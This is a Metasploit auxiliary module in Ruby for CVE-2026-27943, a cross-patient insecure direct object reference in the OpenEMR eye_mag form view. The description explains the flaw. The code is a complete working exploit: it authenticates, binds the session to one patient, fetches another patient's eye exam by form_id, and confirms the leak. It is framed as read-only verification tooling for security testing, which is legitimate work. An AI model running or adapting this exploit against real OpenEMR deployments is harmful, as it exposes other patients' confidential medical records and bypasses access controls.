##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR Eye Exam (eye_mag) Cross-Patient Form IDOR (view.php by form_id)',
        'Description' => %q{
          Insecure Direct Object Reference (CWE-639) in the OpenEMR Eye Exam (eye_mag) form view
          in versions up to and including 8.0.0. interface/forms/eye_mag/view.php loads the exam
          with a query whose only external binding is "forms.form_id = ?" - it is passed just the
          request id (sqlQuery($query10, [$id])) and never constrains forms.pid or forms.encounter
          to the session's active patient/encounter. The loaded row is then @extract()ed into the
          page scope, so $pid and $encounter are overwritten with the loaded form's owner, switching
          the active patient. Any authenticated user can therefore view (and in edit flows modify)
          ANY patient's eye exam by supplying its form id, and the session is silently rebound to
          that patient. The fix (binds the query to the session pid/encounter and dies "Form not
          found" on mismatch) is present from 8.0.0's maintenance line. This module binds the session
          to patient A (PID_A), requests patient B's eye form by id, and confirms B's seeded marker
          AND B's pid/encounter are rendered - a cross-patient read the fixed build blocks. Read-only:
          it reads an operator-seeded throwaway eye exam; nothing is written.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-27943'], ['URL', 'https://github.com/openemr/openemr/commit/c87489bf63f2701b634d948279e104f2ed3df1c0']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID_A', [true, 'Session-bound patient (attacker is on this patient)', 1001]),
        OptInt.new('PID_B', [true, 'Victim patient whose eye exam is read cross-patient', 1002]),
        OptInt.new('FORMID', [true, 'form_id of the victim eye_mag form', 779101]),
        OptString.new('MARKER', [true, 'Distinctive marker stored in the victim eye form (HPI1)', 'AMNDREYEB-x7-crosspatient'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'summary', 'demographics.php'),
      'cookie' => cookie,
      'vars_get' => { 'set_pid' => datastore['PID_A'].to_s, 'site' => datastore['SITE'] }
    )

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'forms', 'eye_mag', 'view.php'),
      'cookie' => cookie,
      'vars_get' => { 'id' => datastore['FORMID'].to_s, 'site' => datastore['SITE'] }
    )
    unless res
      print_error('No response from eye_mag/view.php')
      return
    end

    body = res.body.to_s
    marker = datastore['MARKER']
    pid_b = datastore['PID_B'].to_s
    has_marker = body.include?(marker)
    # the extracted victim pid rebinds the page: <input ... name="pid" ... value="PID_B">
    has_pid = body.match?(/name=["']pid["'][^>]*value=["']#{Regexp.escape(pid_b)}["']/) ||
              body.match?(/value=["']#{Regexp.escape(pid_b)}["'][^>]*name=["']pid["']/)

    print_status("session bound to PID_A=#{datastore['PID_A']}")
    print_status("GET eye_mag/view.php?id=#{datastore['FORMID']} -> HTTP #{res.code}, len=#{body.length}")
    print_status("victim marker rendered=#{has_marker}, page rebound to victim pid #{pid_b}=#{has_pid}")

    if has_marker && has_pid
      print_good("CVE-2026-27943 confirmed - while bound to patient #{datastore['PID_A']}, eye_mag/view.php " \
                 "loaded patient #{datastore['PID_B']}'s exam by form_id (marker present) and rebound the active " \
                 "pid/encounter to the victim. The query binds only forms.form_id; the fix adds a session " \
                 "pid/encounter check. Cross-patient IDOR with session-patient switch.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: "eye_mag view.php cross-patient load (PID_A=#{datastore['PID_A']} read PID_B=#{datastore['PID_B']} form #{datastore['FORMID']})")
    elsif has_marker
      print_error('Marker present but victim pid rebind not observed - partial; check build')
    else
      print_error('Not confirmed (victim marker absent - form not seeded, or build binds the query to session pid)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
